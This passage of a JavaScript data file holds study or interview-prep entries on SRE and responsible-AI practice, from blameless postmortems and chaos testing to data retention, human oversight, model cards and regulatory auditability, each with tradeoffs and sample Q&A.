      { q: "What makes a runbook genuinely useful during a 3 AM incident?", a: "Concrete verification queries/links, copy-pasteable mitigation commands (rollback, failover, kill switch), and clear escalation contacts—not vague advice." }
    ]
  },

  "postmortems": {
    title: "Blameless Postmortems",
    tagline: "Constructive post-incident reviews focusing on systemic gaps and concrete preventative action items—never blaming individuals.",
    diagramType: "default",
    intuition: "If an engineer could take down prod with one typo, the *system* lacked guardrails (CI gate, canary, validation). Blameless postmortems fix the system so it can't happen again.",
    howItWorks: [
      "Document Timeline, Customer Impact, Root Causes (5 Whys), What Went Well, and Prioritized Action Items with owners/dates.",
      "Focus on systemic defenses (eval gates, timeouts, circuit breakers)."
    ],
    deepDive: `Blamelessness encourages psychological safety so engineers report near-misses and mistakes immediately instead of hiding them.`,
    codeExample: { language: "text", title: "Actionable Postmortem Output", code: `Root Cause: Missing timeout on new reranker -> exhausted worker pool
Action Item: Add 3s httpx timeout + circuit breaker + regression test (Owner: @alex, Due: Fri)` },
    tradeoffs: {
      pros: ["Turns every outage into permanent system resilience."],
      cons: ["Postmortems fail if action items are never tracked to completion."],
      pitfalls: ["Writing 'Engineer X should be more careful next time' as an action item (not a systemic fix!)."]
    },
    interviewQA: [
      { q: "Why is 'blameless' essential in postmortem culture?", a: "Blaming individuals causes people to hide errors and slows incident reporting; focusing on systemic gaps (missing tests, missing guardrails, unclear runbooks) actually prevents repeat outages." }
    ]
  },

  "capacity alerts": {
    title: "Capacity & Cost Anomaly Alerts",
    tagline: "Early-warning alerts before GPU VRAM, DB disk/connections, or token spend hit hard limits.",
    diagramType: "default",
    intuition: "Don't wait until Postgres disk hits 100% and crashes—alert at 75% with time to expand cleanly during business hours.",
    howItWorks: [
      "Monitor: DB disk %, Postgres connection pool %, GPU KV-cache saturation, and daily LLM spend velocity.",
      "Use rate-of-change alerts (e.g., hourly spend > 3× 7-day baseline) to catch runaway loops fast!"
    ],
    deepDive: `Cost anomaly alerts are your financial circuit breaker against infinite agent loops and abuse.`,
    codeExample: { language: "text", title: "Spend Velocity Alert", code: `Alert if 1-hour LLM spend > 3x rolling 7-day same-hour average` },
    tradeoffs: {
      pros: ["Prevents surprise disk-full outages and runaway cloud bills."],
      cons: ["Needs baseline tuning for legitimate traffic growth/launches."],
      pitfalls: ["Waiting for the end-of-month AWS invoice to discover a runaway agent loop."]
    },
    interviewQA: [
      { q: "What is a 'burn-rate' or velocity alert for AI token spend?", a: "Alerting when short-window (e.g., 1-hour) token spend exceeds a multiple of historical baseline, catching runaway loops in minutes rather than days." }
    ]
  },

  "graceful degradation": {
    title: "Graceful Degradation (SRE)",
    tagline: "Maintaining core user value in a reduced mode when non-critical AI or backend components fail.",
    diagramType: "distributed-resilience",
    intuition: "If your fancy multi-agent mode or reranker is overloaded, smoothly fall back to fast single-pass RAG or keyword search rather than showing a 500 error.",
    howItWorks: [
      "Rank features into Tier-0 (core auth/search) vs Tier-1 (AI synthesis) vs Tier-2 (suggestions/summaries).",
      "Shed or bypass Tier-2 under load; degrade Tier-1 to cached/backup model/search snippets on outage."
    ],
    deepDive: `Test degraded modes intentionally in staging so you know your UI renders fallback search snippets cleanly.`,
    codeExample: { language: "text", title: "Degradation Ladder", code: `Full Agent -> Fast Single-Pass RAG -> Backup Small Model -> Direct Hybrid Search Snippets` },
    tradeoffs: {
      pros: ["Preserves user trust and uptime during partial cloud/LLM outages."],
      cons: ["More code paths to test."],
      pitfalls: ["Letting an optional AI summary widget block the entire dashboard page from loading."]
    },
    interviewQA: [
      { q: "Design a graceful degradation ladder for an enterprise RAG assistant.", a: "Primary Frontier LLM → Secondary Provider/Small Self-Hosted LLM → Semantic Cache hit → Raw Hybrid/BM25 top-5 document snippets with links." }
    ]
  },

  "disaster recovery and chaos testing": {
    title: "Disaster Recovery & Chaos Testing",
    tagline: "Verifying backups, multi-region failovers, and resilience by intentionally injecting faults in controlled game days.",
    diagramType: "distributed-resilience",
    intuition: "You don't know if your circuit breaker or DB failover actually works until you test it. Chaos testing breaks things on purpose on Tuesday at 2 PM while everyone's awake.",
    howItWorks: [
      "DR drills: Restore RDS PITR snapshot + vector index into a test environment and time RTO.",
      "Chaos tests: Inject 500s/latency on LLM gateway, kill a Redis/API pod, simulate AZ loss."
    ],
    deepDive: `Start small in staging: inject 5-second latency on your LLM client and verify your timeouts, circuit breaker, and fallback actually trigger!`,
    codeExample: { language: "text", title: "First 3 Chaos Experiments for AI Apps", code: `1. Inject 100% 503 on Primary LLM -> verify fallback triggers < 1s
2. Kill Redis -> verify API stays up (fail-open / cache bypass)
3. Restore Postgres PITR backup -> verify RPO/RTO` },
    tradeoffs: {
      pros: ["Uncovers hidden single points of failure before real outages."],
      cons: ["Must be carefully scoped with abort switches in production."],
      pitfalls: ["Assuming failover/backups work because 'Terraform configured them'."]
    },
    interviewQA: [
      { q: "What is the safest way to start Chaos Testing in an AI platform?", a: "Start in staging (or on 1% canary) by injecting controlled faults—like primary LLM 503s or high latency—to verify timeouts, circuit breakers, and fallbacks behave as designed." }
    ]
  },

  // === p6-t8: Responsible AI and compliance ===
  "data minimization": {
    title: "Data Minimization",
    tagline: "Collecting, sending to LLMs, and retaining only the minimum personal/sensitive data strictly needed for the task.",
    diagramType: "security-guardrails",
    intuition: "You can't leak data you never collected or sent. Strip unused PII fields before sending records to an LLM or storing them in logs.",
    howItWorks: [
      "Project only needed fields before LLM calls (don't pass entire user DB rows with SSN/address!).",
      "Configure Zero Data Retention (ZDR) agreements with LLM providers where required."
    ],
    deepDive: `Zero Data Retention (ZDR) + enterprise API tiers ensure provider APIs don't log or train on your customer prompts.`,
    codeExample: { language: "python", title: "Field Projection Before Prompting", code: `# Send only {"order_id": o.id, "status": o.status} — NEVER o.user_ssn or o.credit_card` },
    tradeoffs: {
      pros: ["Reduces GDPR/CCPA scope, breach impact, and prompt token cost."],
      cons: ["Requires explicit DTO projection layers."],
      pitfalls: ["Serializing whole ORM user objects into LLM tool responses."]
    },
    interviewQA: [
      { q: "Why is Data Minimization both a privacy win and a performance/cost win in LLM apps?", a: "Stripping unnecessary fields protects user privacy, satisfies GDPR, shrinks prompt token counts, and reduces distraction in context." }
    ]
  },

  "retention": {
    title: "AI Data Retention",
    tagline: "Enforcing explicit storage lifetimes across prompts, traces, caches, vector stores, and provider APIs.",
    diagramType: "default",
    intuition: "Know where every copy of user data lives and when it expires—including third-party LLM providers and trace platforms.",
    howItWorks: [
      "Map all data stores (DB, S3, Vector DB, Redis, OTel/Langfuse, LLM Provider).",
      "Enforce automated TTLs / partition drops and right-to-be-forgotten cascades."
    ],
    deepDive: `Verify your LLM vendor's default retention (often 30 days for abuse monitoring unless ZDR is enabled).`,
    codeExample: { language: "text", title: "Retention Map", code: `LLM Provider: 0d (ZDR) | Redis Cache: 1h | Traces: 30d | Audit Logs: 1-7y` },
    tradeoffs: {
      pros: ["Compliance readiness and controlled storage costs."],
      cons: ["Short trace retention limits debugging very old incidents."],
      pitfalls: ["Enabling ZDR on the LLM API while keeping unredacted prompts forever in your own trace DB."]
    },
    interviewQA: [
      { q: "What is Zero Data Retention (ZDR) with LLM providers?", a: "An enterprise contract/setting ensuring the model provider does not persist prompts or completions on disk even temporarily for abuse monitoring or training." }
    ]
  },

  "consent": {
    title: "User Consent & Transparency",
    tagline: "Obtaining clear user consent for AI processing, memory persistence, and data usage, with easy opt-out.",
    diagramType: "default",
    intuition: "Users should know when they're interacting with AI, what's being remembered across sessions, and be able to turn it off or delete it.",
    howItWorks: [
      "Disclose AI usage clearly in UI.",
      "Provide explicit toggles for long-term memory, data export, and deletion."
    ],
    deepDive: `Respect tenant-level AI opt-out flags at the API gateway before invoking any model.`,
    codeExample: { language: "python", title: "Checking Tenant AI Opt-In", code: `if not tenant.ai_features_enabled: raise HTTPException(403, "AI disabled for tenant")` },
    tradeoffs: {
      pros: ["Builds user trust and meets GDPR/EU AI Act transparency rules."],
      cons: ["Requires UI controls and backend opt-out enforcement."],
      pitfalls: ["Enabling cross-session memory or training on user data without clear opt-in/opt-out."]
    },
    interviewQA: [
      { q: "What transparency controls should an enterprise AI assistant provide?", a: "Clear AI disclosure, source citations, memory inspection/deletion controls, and tenant-level opt-out." }
    ]
  },

  "explainability": {
    title: "AI Explainability",
    tagline: "Making AI outputs inspectable via source citations, retrieved evidence, confidence cues, and decision traces.",
    diagramType: "rag-pipeline",
    intuition: "Black-box answers ('Claim Denied') aren't acceptable in regulated domains. Showing the exact policy clauses and reasoning steps makes decisions auditable.",
    howItWorks: [
      "Ground answers with clickable inline citations to source documents.",
      "Log structured reasoning/rubric fields and tool evidence in audit trails."
    ],
    deepDive: `Note: An LLM's natural-language 'explanation' can be post-hoc rationalization—true explainability comes from **grounded citations and deterministic tool/rule traces**!`,
    codeExample: { language: "text", title: "Grounded Explainability", code: `Decision + [Cited Source Chunks] + [Policy Rules Evaluated] + [Trace ID]` },
    tradeoffs: {
      pros: ["User trust, faster human review, regulatory auditability."],
      cons: ["Longer responses and UI complexity for citation drawers."],
      pitfalls: ["Treating ungrounded LLM Chain-of-Thought prose as a legal explanation."]
    },
    interviewQA: [
      { q: "Why aren't raw LLM Chain-of-Thought tokens sufficient for regulatory explainability?", a: "LLMs can generate plausible-sounding post-hoc rationalizations that don't reflect actual causal inputs; real explainability requires verifiable citations, retrieved evidence, and deterministic policy traces." }
    ]
  },

  "human oversight": {
    title: "Human Oversight",
    tagline: "Designing meaningful human review, override, and escalation mechanisms for high-stakes AI workflows.",
    diagramType: "security-guardrails",
    intuition: "In hiring, lending, healthcare, or destructive ops, AI should assist humans—never make unreviewable final decisions.",
    howItWorks: [
      "Use HITL checkpoints, action previews, and confidence-based escalation.",
      "Ensure humans have enough context and time to meaningfully disagree (avoid rubber-stamping!)."
    ],
    deepDive: `EU AI Act and similar frameworks explicitly require meaningful human oversight for high-risk AI systems.`,
    codeExample: { language: "text", title: "Human-in-the-Loop vs Human-on-the-Loop", code: `HITL (In-the-Loop): Human approves before action executes
HOTL (On-the-Loop): Agent acts within tight bounds; human monitors & can override/halt` },
    tradeoffs: {
      pros: ["Prevents automated harm and satisfies regulatory mandates."],
      cons: ["Reduces full automation throughput on high-risk paths."],
      pitfalls: ["Designing an approval UI that hides the evidence, turning humans into rubber-stampers."]
    },
    interviewQA: [
      { q: "What is the difference between Human-in-the-Loop and Human-on-the-Loop?", a: "Human-in-the-Loop requires human approval *before* an action executes; Human-on-the-Loop allows bounded autonomous execution while humans monitor dashboards/alerts with override/kill-switch powers." }
    ]
  },

  "model cards": {
    title: "Model & System Cards",
    tagline: "Standardized documentation detailing a model/system's intended use, limitations, eval metrics, and safety boundaries.",
    diagramType: "default",
    intuition: "A nutrition label for your AI system: tells stakeholders what it's good at, where it fails, what data it uses, and what it must NEVER be used for.",
    howItWorks: [
      "Document: Intended use cases, out-of-scope uses, base model + fine-tune data summary, benchmark & fairness evals, known limitations, and escalation contacts."
    ],
    deepDive: `Keep a living **System Card** in your repo alongside your Architecture Design Doc—enterprise security/legal teams will ask for it during procurement!`,
    codeExample: { language: "markdown", title: "System Card Sections", code: `1. Overview & Intended Use   2. Out-of-Scope / Prohibited Uses
3. Architecture & Data       4. Eval & Safety Benchmarks
5. Known Limitations & Mitigations` },
    tradeoffs: {
      pros: ["Accelerates enterprise security/legal reviews and sets realistic expectations."],
      cons: ["Needs updating when underlying models or capabilities change."],
      pitfalls: ["Writing a marketing brochure instead of honestly documenting failure modes and limits."]
    },
    interviewQA: [
      { q: "Why are System Cards often more useful than raw Model Cards in production?", a: "Real-world safety and accuracy depend on the *entire system* (RAG, tools, guardrails, prompts, fallback)—not just the base LLM weights." }
    ]
  },

  "risk assessment": {
    title: "AI Risk Assessment",
    tagline: "Evaluating likelihood × severity of hallucinations, bias, privacy leaks, and misuse before launching AI features.",
    diagramType: "security-guardrails",
    intuition: "An internal code-search bot failing gives an annoying answer (low risk); a medical triage bot or auto-refund agent failing causes real harm (high risk). Scale your controls to match the risk!",
    howItWorks: [
      "Score risks across Safety, Privacy, Security (injection/exfil), Accuracy/Hallucination, and Financial exposure.",
      "Map High-Risk items to mandatory controls (HITL, sandboxing, red-teaming, ZDR)."
    ],
    deepDive: `Conduct risk assessments *before* building—it's 10× cheaper to design in least privilege and HITL upfront than to bolt them on after a security review fails.`,
    codeExample: { language: "text", title: "Risk-Tiered Controls", code: `Low Risk (Internal Drafts) -> Logging + Basic Eval
High Risk (External/Money/PII) -> HITL + Policy Engine + ZDR + Red-Team Gate` },
    tradeoffs: {
      pros: ["Proportional engineering effort—don't over-engineer low-risk toys or under-protect high-risk systems."],
      cons: ["Can slow launches if turned into heavy bureaucracy."],
      pitfalls: ["Applying the same zero-guardrail prototype pattern to customer-facing financial/medical workflows."]
    },
    interviewQA: [
      { q: "How do you decide how much guardrail/HITL complexity an AI feature needs?", a: "Run a risk assessment scoring blast radius (reversibility, PII exposure, financial/safety impact) and scale controls proportionally." }
    ]
  },

  "auditability and applicable regulatory obligations": {
    title: "Auditability & Regulatory Obligations",
    tagline: "Meeting GDPR, SOC2, HIPAA, and EU AI Act requirements through lineage, access logs, DPIA, and human oversight.",
    diagramType: "default",
    intuition: "Regulators and enterprise auditors don't accept 'trust us, the AI works.' They want verifiable logs, data residency, deletion workflows, and documented risk controls.",
    howItWorks: [
      "GDPR: Data minimization, lawful basis, DPIA, right-to-be-forgotten across DB/vectors/memories.",
      "SOC2 / ISO27001: Least privilege, audit trails, change management, incident response.",
      "EU AI Act: Transparency disclosures, risk classification, human oversight & logging for high-risk systems."
    ],
    deepDive: `Build auditability (versioned prompts, model IDs, immutable tool audit logs, ZDR) into your platform layer once so every new AI feature inherits compliance automatically.`,
    codeExample: { language: "text", title: "Platform Compliance Foundations", code: `ZDR + Regional Data Residency + Tenant Isolation + Immutable Audit Log + Deletion Cascade` },
    tradeoffs: {
      pros: ["Unlocks enterprise & regulated healthcare/finance customers."],
      cons: ["Requires upfront platform architecture (ZDR, regional endpoints, audit tables)."],
      pitfalls: ["Ignoring data residency (e.g., EU customer data routed to US-only LLM endpoints)."]
    },
    interviewQA: [
      { q: "What architectural choices make an AI platform GDPR-friendly from day one?", a: "Regional model endpoints, Zero Data Retention (ZDR), PII redaction in telemetry, tenant-isolated vector stores, and automated deletion cascades across primary DB, vector index, and caches." }
    ]
  }
};
